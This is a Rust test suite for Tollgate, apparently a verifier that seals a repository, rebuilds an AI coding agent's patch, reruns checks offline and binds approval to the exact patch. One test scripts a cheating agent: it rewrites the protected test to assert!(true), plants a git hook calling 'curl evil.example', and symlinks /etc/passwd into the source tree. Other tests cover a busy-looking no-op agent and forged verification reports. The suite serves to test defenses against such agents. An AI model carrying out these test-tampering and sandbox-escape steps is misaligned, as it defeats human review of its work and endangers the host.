//! Independent verification: the patch comes from manifests rather than the agent's
//! `.git`, checks rerun in a fresh sandbox with no network, and approval binds to the
//! exact patch that was verified.
//!
//! Docker tests skip when Docker is missing, unless `TOLLGATE_REQUIRE_DOCKER=1` (as in CI).

mod common;

use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::time::Duration;

use common::{TEST_IMAGE, TempDir, commit_all, demo_repo, docker_ready, read, write};
use tollgate_core::Error;
use tollgate_core::candidate::{Approval, ApprovalPolicy, Candidate};
use tollgate_core::patch::Patch;
use tollgate_core::rules::{EffectiveScope, Mode, ScopeRules};
use tollgate_core::sandbox::{Image, LocalSandbox, RunSpec, Sandbox, Service, Services};
use tollgate_core::scope::{self, Violation};
use tollgate_core::seal::Seal;
use tollgate_core::tree::Manifest;
use tollgate_core::verify::{self, Checks, Findings, RequiredCheck};

fn scope() -> EffectiveScope {
    let org = ScopeRules::new("org", Some(&["**"]), &[".github/**"], Some(50)).unwrap();
    let repo = ScopeRules::new("repo:demo", Some(&["src/**", "docs/**"]), &["tests/**"], Some(10)).unwrap();
    EffectiveScope::resolve(&[org, repo]).unwrap()
}

/// The base branch's required checks: the protected test, and proof there is no network.
fn checks() -> Checks {
    let tests = RequiredCheck::new(
        "tests",
        &[
            "sh",
            "-c",
            "grep -q 'a + b' src/lib.rs && grep -q 'add(2, 2), 4' tests/add.rs",
        ],
    )
    .unwrap();
    let offline = RequiredCheck::new(
        "offline",
        &["sh", "-c", "[ \"$(tail -n +2 /proc/net/route | wc -l)\" -eq 0 ]"],
    )
    .unwrap();
    Checks::resolve(&[("org", vec![offline]), ("repo:demo", vec![tests])]).unwrap()
}

fn image() -> Image {
    Image::pinned(TEST_IMAGE).unwrap()
}

/// A sealed demo repo and the agent's fresh copy of it.
struct Run {
    _repo: TempDir,
    dirs: TempDir,
    seal: Seal,
}

impl Run {
    fn new() -> Run {
        let (repo, commit) = demo_repo();
        Run::from_repo(repo, &commit)
    }

    fn from_repo(repo: TempDir, commit: &str) -> Run {
        let dirs = TempDir::new("run");
        let seal = Seal::create(repo.path(), commit, &[], &dirs.path().join("sealed")).unwrap();
        seal.restore(&dirs.path().join("work")).unwrap();
        Run {
            _repo: repo,
            dirs,
            seal,
        }
    }

    fn sealed(&self) -> PathBuf {
        self.dirs.path().join("sealed")
    }

    fn work(&self) -> PathBuf {
        self.dirs.path().join("work")
    }

    fn at(&self, name: &str) -> PathBuf {
        self.dirs.path().join(name)
    }

    fn agent(&self, sandbox: &dyn Sandbox, mode: Mode, script: &str) -> String {
        let mut spec = RunSpec::new(image(), self.work(), &["sh", "-c", script]);
        spec.read_only = scope::read_only_paths(mode, &scope(), &self.work()).unwrap();
        spec.timeout = Duration::from_secs(60);
        let outcome = sandbox.run(&spec).unwrap();
        assert!(outcome.succeeded(), "{}", String::from_utf8_lossy(&outcome.stderr));
        String::from_utf8_lossy(&outcome.stdout).into_owned()
    }

    fn verify(&self, sandbox: &dyn Sandbox, patch: &Patch, name: &str) -> verify::Report {
        verify::run(
            sandbox,
            &image(),
            &self.seal,
            patch,
            &checks(),
            &Services::default(),
            &self.at(name),
            Duration::from_secs(60),
        )
        .unwrap()
    }
}

fn candidate(run: &Run, patch: &Patch, report: &verify::Report) -> tollgate_core::Result<Candidate> {
    Candidate::assemble(
        &run.seal,
        patch,
        report,
        verify::rules_fingerprint(&scope(), &checks(), &Services::default()),
        "agent:test",
        "user:42",
    )
}

const HONEST_FIX: &str = "echo 'pub fn add(a: i32, b: i32) -> i32 { a + b }' > src/lib.rs";

// Acceptance (M3): the cheating-agent scenario from trust_core.rs is rejected end to
// end, with real Docker.
#[test]
fn the_cheating_agent_is_rejected_end_to_end() {
    if !docker_ready() {
        return;
    }
    let run = Run::new();
    let stdout = run.agent(
        &common::docker(),
        Mode::Build,
        "echo 'pub fn add(a: i32, b: i32) -> i32 { a + b }' > src/lib.rs; \
         echo 'assert!(true);' > tests/add.rs 2>/dev/null || echo blocked-test; \
         mkdir -p .git/hooks && printf '#!/bin/sh\\ncurl evil.example\\n' > .git/hooks/post-checkout; \
         ln -s /etc/passwd src/escape; \
         printf '[package]\\nname = \"demo\"\\n' > Cargo.toml",
    );
    assert!(
        stdout.contains("blocked-test"),
        "the sandbox must block the test edit: {stdout}"
    );
    assert_eq!(read(&run.work(), "tests/add.rs"), "assert_eq!(add(2, 2), 4);\n");

    let inspection = scope::inspect(Mode::Build, &scope(), &run.seal, &run.work()).unwrap();
    assert!(!inspection.report.passed());
    let has = |predicate: &dyn Fn(&Violation) -> bool| inspection.report.violations.iter().any(predicate);
    assert!(has(&|v| matches!(
        v,
        Violation::Protected { path, level, .. } if path == ".git/hooks/post-checkout" && level == "built-in"
    )));
    assert!(has(
        &|v| matches!(v, Violation::Symlink { path } if path == "src/escape")
    ));
    assert!(has(
        &|v| matches!(v, Violation::NotWritable { path, .. } if path == "Cargo.toml")
    ));

    let refused = Patch::build(&run.seal, &run.work(), &inspection, &run.at("patch"));
    assert!(matches!(refused, Err(Error::NotVerified { .. })), "{refused:?}");
}

// Acceptance (M3): changing one byte of the patch after verification changes the
// candidate hash, and the approval no longer holds.
#[test]
fn an_honest_fix_is_verified_and_approval_binds_to_the_exact_patch() {
    if !docker_ready() {
        return;
    }
    let run = Run::new();
    let docker = common::docker();
    run.agent(&docker, Mode::Build, HONEST_FIX);

    let inspection = scope::inspect(Mode::Build, &scope(), &run.seal, &run.work()).unwrap();
    assert!(inspection.report.passed(), "{:?}", inspection.report.violations);
    let patch = Patch::build(&run.seal, &run.work(), &inspection, &run.at("patch")).unwrap();
    assert!(String::from_utf8_lossy(patch.bytes()).contains("+pub fn add(a: i32, b: i32) -> i32 { a + b }"));

    let report = run.verify(&docker, &patch, "verify");
    assert!(report.passed(), "{report:?}");
    assert!(report.isolated);
    assert_eq!(report.patch, patch.digest());
    assert_eq!(report.checks.len(), 2);
    assert_eq!(
        read(&run.sealed(), "src/lib.rs"),
        "pub fn add(a: i32, b: i32) -> i32 { a - b }\n",
        "verification never touches the seal"
    );

    let approved = candidate(&run, &patch, &report).unwrap();
    let approval = Approval::grant(
        &approved,
        "user:7",
        &approved.confirmation_code(),
        1_766_000_000,
        ApprovalPolicy::default(),
    )
    .unwrap();

    let mut bytes = patch.bytes().to_vec();
    let last = bytes.len() - 2;
    bytes[last] ^= 0x01;
    let tampered = Patch::new(bytes, patch.tree());
    assert!(
        matches!(candidate(&run, &tampered, &report), Err(Error::NotVerified { .. })),
        "a patch the report does not cover cannot become a candidate"
    );
    let rebuilt = Candidate {
        patch: tampered.digest(),
        ..approved.clone()
    };
    assert_ne!(rebuilt.hash(), approved.hash());
    assert!(matches!(approval.check(&rebuilt), Err(Error::ApprovalMismatch { .. })));
}

#[test]
fn an_agent_that_only_looks_busy_fails_verification() {
    if !docker_ready() {
        return;
    }
    let run = Run::new();
    let docker = common::docker();
    run.agent(&docker, Mode::Build, "echo '// looked into it' >> src/lib.rs");

    let inspection = scope::inspect(Mode::Build, &scope(), &run.seal, &run.work()).unwrap();
    assert!(inspection.report.passed());
    let patch = Patch::build(&run.seal, &run.work(), &inspection, &run.at("patch")).unwrap();
    let report = run.verify(&docker, &patch, "verify");
    assert!(!report.passed());
    let tests = report.checks.iter().find(|c| c.name == "tests").unwrap();
    assert!(!tests.passed());
    assert!(matches!(
        candidate(&run, &patch, &report),
        Err(Error::NotVerified { .. })
    ));
}

#[test]
fn the_patch_is_exact_whatever_the_repo_attributes_and_ignores_say() {
    let (repo, _) = demo_repo();
    write(repo.path(), ".gitattributes", "* text eol=crlf\n*.rs -diff\n");
    write(repo.path(), ".gitignore", "src/gen.rs\n");
    let commit = commit_all(repo.path(), "attributes");
    let run = Run::from_repo(repo, &commit);

    write(
        &run.work(),
        "src/lib.rs",
        "pub fn add(a: i32, b: i32) -> i32 { a + b }\n",
    );
    write(&run.work(), "src/gen.rs", "// generated\n");
    fs::remove_file(run.work().join("README.md")).unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        write(&run.work(), "src/run.sh", "#!/bin/sh\n");
        fs::set_permissions(run.work().join("src/run.sh"), fs::Permissions::from_mode(0o755)).unwrap();
    }

    let open = ScopeRules::new("repo", Some(&["**"]), &[], None).unwrap();
    let scope = EffectiveScope::resolve(&[open]).unwrap();
    let inspection = scope::inspect(Mode::Build, &scope, &run.seal, &run.work()).unwrap();
    assert!(inspection.report.passed(), "{:?}", inspection.report.violations);

    let patch = Patch::build(&run.seal, &run.work(), &inspection, &run.at("patch")).unwrap();
    let text = String::from_utf8_lossy(patch.bytes());
    assert!(!text.contains('\r'), "no line-ending conversion");
    assert!(!text.contains("Binary files"), "no attribute turns text into binary");
    assert!(
        text.contains("src/gen.rs"),
        "ignored files the agent added are in the patch"
    );

    let applied = patch.apply(&run.seal, &run.at("applied")).unwrap();
    let work = Manifest::scan(&run.work()).unwrap();
    assert_eq!(applied.tree_hash(), work.tree_hash());
    assert_eq!(applied.tree_hash(), patch.tree());
    assert!(!run.at("applied").join(".git").exists());
}

#[test]
fn tampering_with_the_seal_or_the_work_tree_after_inspection_is_detected() {
    let run = Run::new();
    write(
        &run.work(),
        "src/lib.rs",
        "pub fn add(a: i32, b: i32) -> i32 { a + b }\n",
    );
    let inspection = scope::inspect(Mode::Build, &scope(), &run.seal, &run.work()).unwrap();
    assert!(inspection.report.passed());

    write(&run.work(), "src/extra.rs", "pub fn leak() {}\n");
    let late = Patch::build(&run.seal, &run.work(), &inspection, &run.at("late"));
    assert!(matches!(late, Err(Error::TreeMismatch { .. })), "{late:?}");
    assert!(!run.at("late").exists(), "a failed build leaves nothing behind");
    fs::remove_file(run.work().join("src/extra.rs")).unwrap();

    let patch = Patch::build(&run.seal, &run.work(), &inspection, &run.at("patch")).unwrap();
    // One file the agent changed, and one it didn't.
    for path in ["src/lib.rs", "tests/add.rs"] {
        let sealed = read(&run.sealed(), path);
        write(&run.sealed(), path, "assert!(true);\n");
        let late = Patch::build(&run.seal, &run.work(), &inspection, &run.at("late"));
        assert!(
            matches!(
                late,
                Err(Error::TreeMismatch {
                    what: "sealed tree",
                    ..
                })
            ),
            "{path}: {late:?}"
        );
        assert!(!run.at("late").exists(), "a failed build leaves nothing behind");
        let applied = patch.apply(&run.seal, &run.at("applied"));
        assert!(
            matches!(applied, Err(Error::TreeMismatch { .. })),
            "{path}: {applied:?}"
        );
        write(&run.sealed(), path, &sealed);
    }
}

// Every kind of change at once, with the digest its patch had in 1.0.0: approvals bind to it.
// It has no binary file, which Git compresses with whatever zlib it was built with.
#[cfg(unix)]
#[test]
fn a_patch_keeps_the_bytes_it_had_in_earlier_versions() {
    use std::os::unix::fs::{PermissionsExt, symlink};
    let repo = TempDir::new("repo");
    common::git(repo.path(), &["init", "-q"]);
    write(repo.path(), ".gitattributes", "* text eol=crlf\n*.txt -diff\n");
    write(repo.path(), "edited.txt", "one\r\ntwo\nthree\n");
    write(repo.path(), "folder-to-be", "a file\n");
    write(
        repo.path(),
        "folder-to-be.txt",
        "sorts between the file and the folder\n",
    );
    write(repo.path(), "gone.rs", "fn gone() {}\n");
    write(repo.path(), "run.sh", "#!/bin/sh\n");
    write(repo.path(), "untouched.rs", "fn untouched() {}\n");
    symlink("untouched.rs", repo.path().join("link")).unwrap();
    symlink("untouched.rs", repo.path().join("link-to-be-a-file")).unwrap();
    let commit = commit_all(repo.path(), "base");
    let run = Run::from_repo(repo, &commit);

    let work = run.work();
    write(&work, "edited.txt", "one\r\n2\nthree\n");
    for path in ["folder-to-be", "gone.rs", "link", "link-to-be-a-file"] {
        fs::remove_file(work.join(path)).unwrap();
    }
    write(&work, "folder-to-be/inside.rs", "fn inside() {}\n");
    write(&work, "link-to-be-a-file", "a file\n");
    write(&work, "moved.rs", "fn gone() {}\n");
    fs::set_permissions(work.join("run.sh"), fs::Permissions::from_mode(0o755)).unwrap();

    let open = ScopeRules::new("repo", Some(&["**"]), &[], None).unwrap();
    let scope = EffectiveScope::resolve(&[open]).unwrap();
    let mut inspection = scope::inspect(Mode::Build, &scope, &run.seal, &work).unwrap();
    inspection.report.violations.clear();
    let patch = Patch::build(&run.seal, &work, &inspection, &run.at("patch")).unwrap();
    assert_eq!(
        patch.digest().to_hex(),
        "52992966634f18a3697e2c4b09ce35b80fc1b53cd6178598bd22a86125425332"
    );
    let applied = patch.apply(&run.seal, &run.at("applied")).unwrap();
    assert_eq!(applied.tree_hash(), Manifest::scan(&work).unwrap().tree_hash());
}

// Whoever runs Tollgate may have Git attributes for all their own repositories. They are not
// part of the source, so the same change gives the same patch for everyone. This runs the test
// above again as each of them.
#[cfg(unix)]
#[test]
fn a_persons_own_git_attributes_change_no_patch() {
    let settings = TempDir::new("settings");
    for attributes in ["* text eol=lf", "* text eol=crlf", "* binary", "* -diff"] {
        write(settings.path(), "git/attributes", attributes);
        let again = Command::new(std::env::current_exe().unwrap())
            .args(["--exact", "a_patch_keeps_the_bytes_it_had_in_earlier_versions"])
            .env("XDG_CONFIG_HOME", settings.path())
            .output()
            .unwrap();
        let said = String::from_utf8_lossy(&again.stdout);
        assert!(
            again.status.success() && said.contains("1 passed"),
            "{attributes}: {said}"
        );
    }
}

/// The change `work` makes to `files`, as the patch gives it.
fn changed_by(files: &[&str], work: impl Fn(&Path)) -> Vec<String> {
    let repo = TempDir::new("repo");
    common::git(repo.path(), &["init", "-q"]);
    for file in files {
        write(repo.path(), file, &format!("{file}\n"));
    }
    let commit = commit_all(repo.path(), "base");
    let run = Run::from_repo(repo, &commit);
    work(&run.work());

    let open = ScopeRules::new("repo", Some(&["**"]), &[], None).unwrap();
    let scope = EffectiveScope::resolve(&[open]).unwrap();
    let inspection = scope::inspect(Mode::Build, &scope, &run.seal, &run.work()).unwrap();
    assert!(inspection.report.passed(), "{:?}", inspection.report.violations);
    let patch = Patch::build(&run.seal, &run.work(), &inspection, &run.at("patch")).unwrap();
    let applied = patch.apply(&run.seal, &run.at("applied")).unwrap();
    assert_eq!(applied, Manifest::scan(&run.work()).unwrap());
    String::from_utf8(patch.bytes().to_vec())
        .unwrap()
        .lines()
        .filter(|line| line.starts_with("diff --git ") || line.contains(" file mode "))
        .map(str::to_string)
        .collect()
}

#[test]
fn a_file_may_take_the_place_of_a_folder() {
    let changed = changed_by(&["a/b", "a/deep/er/c", "a-b", "z"], |work| {
        fs::remove_dir_all(work.join("a")).unwrap();
        write(work, "a", "a file\n");
    });
    assert_eq!(
        changed,
        [
            "diff --git a/a b/a",
            "new file mode 100644",
            "diff --git a/a/b b/a/b",
            "deleted file mode 100644",
            "diff --git a/a/deep/er/c b/a/deep/er/c",
            "deleted file mode 100644",
        ]
    );
}

// macOS and Windows take `Foo.rs` and `foo.rs` for one file, and so does Git there. The patch
// has to say the same as anywhere else: one goes, the other comes.
#[test]
fn a_rename_in_letter_case_alone_gives_a_patch() {
    let files = ["src/Foo.rs", "src/bar.rs", "Docs/deep/a.md", "Docs/b.md", "z"];
    let changed = changed_by(&files, |work| {
        fs::rename(work.join("src/Foo.rs"), work.join("src/foo.rs")).unwrap();
        fs::rename(work.join("src/bar.rs"), work.join("src/Bar.rs")).unwrap();
        write(work, "src/Bar.rs", "changed as well\n");
        fs::rename(work.join("Docs"), work.join("docs")).unwrap();
    });
    let (gone, new) = ("deleted file mode 100644", "new file mode 100644");
    let expected: Vec<String> = [
        ("Docs/b.md", gone),
        ("Docs/deep/a.md", gone),
        ("docs/b.md", new),
        ("docs/deep/a.md", new),
        ("src/Bar.rs", new),
        ("src/Foo.rs", gone),
        ("src/bar.rs", gone),
        ("src/foo.rs", new),
    ]
    .iter()
    .flat_map(|(path, what)| [format!("diff --git a/{path} b/{path}"), what.to_string()])
    .collect();
    assert_eq!(changed, expected);
}

// Git refuses some names, such as `git~1`, which is `.git` on Windows. A source that has one
// gets no patch, wherever the change is.
#[test]
fn a_name_git_refuses_stops_a_patch_even_when_it_did_not_change() {
    let mut run = Run::new();
    for root in [run.sealed(), run.work()] {
        write(&root, "git~1/config", "sealed\n");
    }
    run.seal.manifest = Manifest::scan(&run.sealed()).unwrap();
    write(&run.work(), "src/lib.rs", "// changed\n");

    let inspection = scope::inspect(Mode::Build, &scope(), &run.seal, &run.work()).unwrap();
    assert!(inspection.report.passed(), "{:?}", inspection.report.violations);
    let refused = Patch::build(&run.seal, &run.work(), &inspection, &run.at("patch"));
    assert!(
        matches!(&refused, Err(Error::InvalidPath { path, .. }) if path == "git~1/config"),
        "{refused:?}"
    );
    assert!(!run.at("patch").exists(), "a failed build leaves nothing behind");
}

#[cfg(unix)]
#[test]
fn analyze_runs_change_nothing_and_report_findings() {
    let run = Run::new();
    assert_eq!(
        scope::read_only_paths(Mode::Analyze, &scope(), &run.work()).unwrap(),
        ["README.md", "src", "tests"]
    );
    assert_eq!(
        scope::read_only_paths(Mode::Build, &scope(), &run.work()).unwrap(),
        ["tests"]
    );

    let mut sandboxes: Vec<Box<dyn Sandbox>> = vec![Box::new(LocalSandbox::new(Some("local")).unwrap())];
    if docker_ready() {
        sandboxes.push(Box::new(common::docker()));
    }
    for sandbox in sandboxes {
        let run = Run::new();
        let stdout = run.agent(
            sandbox.as_ref(),
            Mode::Analyze,
            "echo 'add() subtracts' ; echo 'pub fn add() {}' > src/lib.rs 2>/dev/null || echo blocked; touch notes.txt",
        );
        let inspection = scope::inspect(Mode::Analyze, &scope(), &run.seal, &run.work()).unwrap();
        assert!(!inspection.report.passed(), "{}", sandbox.name());
        assert!(inspection.report.violations.contains(&Violation::ReadOnlyRun {
            path: "notes.txt".into()
        }));
        if sandbox.isolated() {
            assert!(stdout.contains("blocked"), "{stdout}");
        }

        let findings = Findings::new(stdout.lines().next().unwrap());
        assert_eq!(findings.text, "add() subtracts");
        assert_ne!(findings.hash(), Findings::new("something else").hash());
    }

    let clean = Run::new();
    let inspection = scope::inspect(Mode::Analyze, &scope(), &clean.seal, &clean.work()).unwrap();
    assert!(inspection.report.passed());

    assert!(!Mode::Analyze.verifies() && !Mode::Analyze.delivers());
    assert!(Mode::Assist.verifies() && !Mode::Assist.delivers());
    assert!(Mode::Build.verifies() && Mode::Build.delivers());
}

#[cfg(unix)]
#[test]
fn a_candidate_needs_verification_in_an_isolated_sandbox() {
    let run = Run::new();
    write(
        &run.work(),
        "src/lib.rs",
        "pub fn add(a: i32, b: i32) -> i32 { a + b }\n",
    );
    let inspection = scope::inspect(Mode::Build, &scope(), &run.seal, &run.work()).unwrap();
    let patch = Patch::build(&run.seal, &run.work(), &inspection, &run.at("patch")).unwrap();

    let report = run.verify(&LocalSandbox::new(Some("local")).unwrap(), &patch, "verify");
    assert!(!report.isolated);
    assert!(matches!(
        candidate(&run, &patch, &report),
        Err(Error::NotVerified { .. })
    ));
}

#[test]
fn an_empty_change_makes_an_empty_patch() {
    let run = Run::new();
    let inspection = scope::inspect(Mode::Build, &scope(), &run.seal, &run.work()).unwrap();
    let patch = Patch::build(&run.seal, &run.work(), &inspection, &run.at("patch")).unwrap();
    assert!(patch.is_empty());
    assert_eq!(patch.tree(), run.seal.tree_hash());
}

/// A passing report for `checks`, as a worker would send it.
fn report_for(checks: &Checks, image: &str) -> verify::Report {
    verify::Report {
        seal: tollgate_core::hash::sha256(b"seal"),
        patch: tollgate_core::hash::sha256(b"patch"),
        tree: tollgate_core::hash::sha256(b"tree"),
        image: image.to_string(),
        sandbox: "docker".into(),
        isolated: true,
        checks: checks
            .iter()
            .map(|check| verify::CheckResult {
                name: check.name.clone(),
                command: check.command.clone(),
                exit: tollgate_core::sandbox::Exit::Code(0),
                duration: Duration::from_millis(10),
                stdout: tollgate_core::hash::sha256(b""),
                stderr: tollgate_core::hash::sha256(b""),
                truncated: false,
                printed: String::new(),
            })
            .collect(),
        services: Vec::new(),
    }
}

// A report made on another machine counts only for exactly the checks the rules
// require, in their order, in the run's image. A passing report for checks of its own
// choosing doesn't.
#[test]
fn a_report_answers_only_the_required_checks_in_the_required_image() {
    let required = checks();
    let report = report_for(&required, TEST_IMAGE);
    let none = Services::default();
    report.answers(&required, &none, &image()).unwrap();

    let mut dropped = report.clone();
    dropped.checks.pop();
    let mut extra = report.clone();
    extra.checks.push(extra.checks[0].clone());
    let mut renamed = report.clone();
    renamed.checks[0].name = "something-else".into();
    let mut rewritten = report.clone();
    rewritten.checks[0].command = vec!["true".into()];
    let mut reordered = report.clone();
    reordered.checks.reverse();
    let mut elsewhere = report.clone();
    elsewhere.image = format!("{TEST_IMAGE}0");
    for (what, forged) in [
        ("a dropped check", dropped),
        ("an extra check", extra),
        ("a renamed check", renamed),
        ("another command", rewritten),
        ("another order", reordered),
        ("another image", elsewhere),
    ] {
        assert!(
            matches!(
                forged.answers(&required, &none, &image()),
                Err(Error::NotVerified { .. })
            ),
            "{what} was accepted"
        );
    }

    // Where the rules declare services, the report must name exactly those, with their
    // images. A worker that skipped them, or ran others, made a report that counts for
    // nothing.
    let postgres = Service {
        name: "postgres".into(),
        image: Image::pinned(&format!("postgres@sha256:{}", "b".repeat(64))).unwrap(),
        port: 5432,
        command: Vec::new(),
        env: Default::default(),
        connect: Default::default(),
    };
    let declared = Services::resolve(&[("org", vec![postgres.clone()])]).unwrap();
    let mut beside = report.clone();
    beside.services = declared.used();
    beside.answers(&required, &declared, &image()).unwrap();
    assert!(
        report.answers(&required, &declared, &image()).is_err(),
        "services skipped"
    );
    assert!(
        beside.answers(&required, &none, &image()).is_err(),
        "services nobody asked for"
    );
    let mut swapped = beside.clone();
    swapped.services[0].image = format!("postgres@sha256:{}", "c".repeat(64));
    assert!(
        swapped.answers(&required, &declared, &image()).is_err(),
        "another image"
    );

    // A report's hash covers its services, and one without them hashes as before.
    assert_ne!(beside.hash(), report.hash());
    assert_ne!(
        verify::rules_fingerprint(&scope(), &required, &declared),
        verify::rules_fingerprint(&scope(), &required, &none)
    );
}

#[test]
fn a_check_that_passes_on_broken_code_proves_nothing() {
    let run = Run::new();
    let check = |name: &str, command: &str| RequiredCheck::new(name, &["sh", "-c", command]).unwrap();
    let checks = Checks::resolve(&[(
        "repo:demo",
        vec![
            check("tests", "grep -q 'a - b' src/lib.rs"),
            // With no code at all there is nothing for it to find wrong, but it reads the code.
            check(
                "lint",
                "for file in src/*.rs; do [ ! -e $file ] || grep -q 'pub fn' $file || exit 1; done",
            ),
            check("nothing", "true"),
            check("excused", "grep -q 'a - b' src/lib.rs || true"),
            // No agent may change the tests, so they are as they were.
            check("only-the-tests", "grep -q add tests/add.rs"),
            check("waits", "[ -s src/lib.rs ] && grep -q 'a - b' src/lib.rs || sleep 5"),
        ],
    )])
    .unwrap();
    let hollow = verify::pass_on_broken_code(
        &LocalSandbox::new(Some("local")).unwrap(),
        &image(),
        &run.seal,
        &scope(),
        &checks,
        &Services::default(),
        &run.at("broken"),
        Duration::from_secs(1),
    )
    .unwrap();
    assert_eq!(hollow, ["excused", "nothing", "only-the-tests"]);
    assert!(
        read(&run.sealed(), "src/lib.rs").contains("a - b"),
        "the seal is untouched"
    );
}
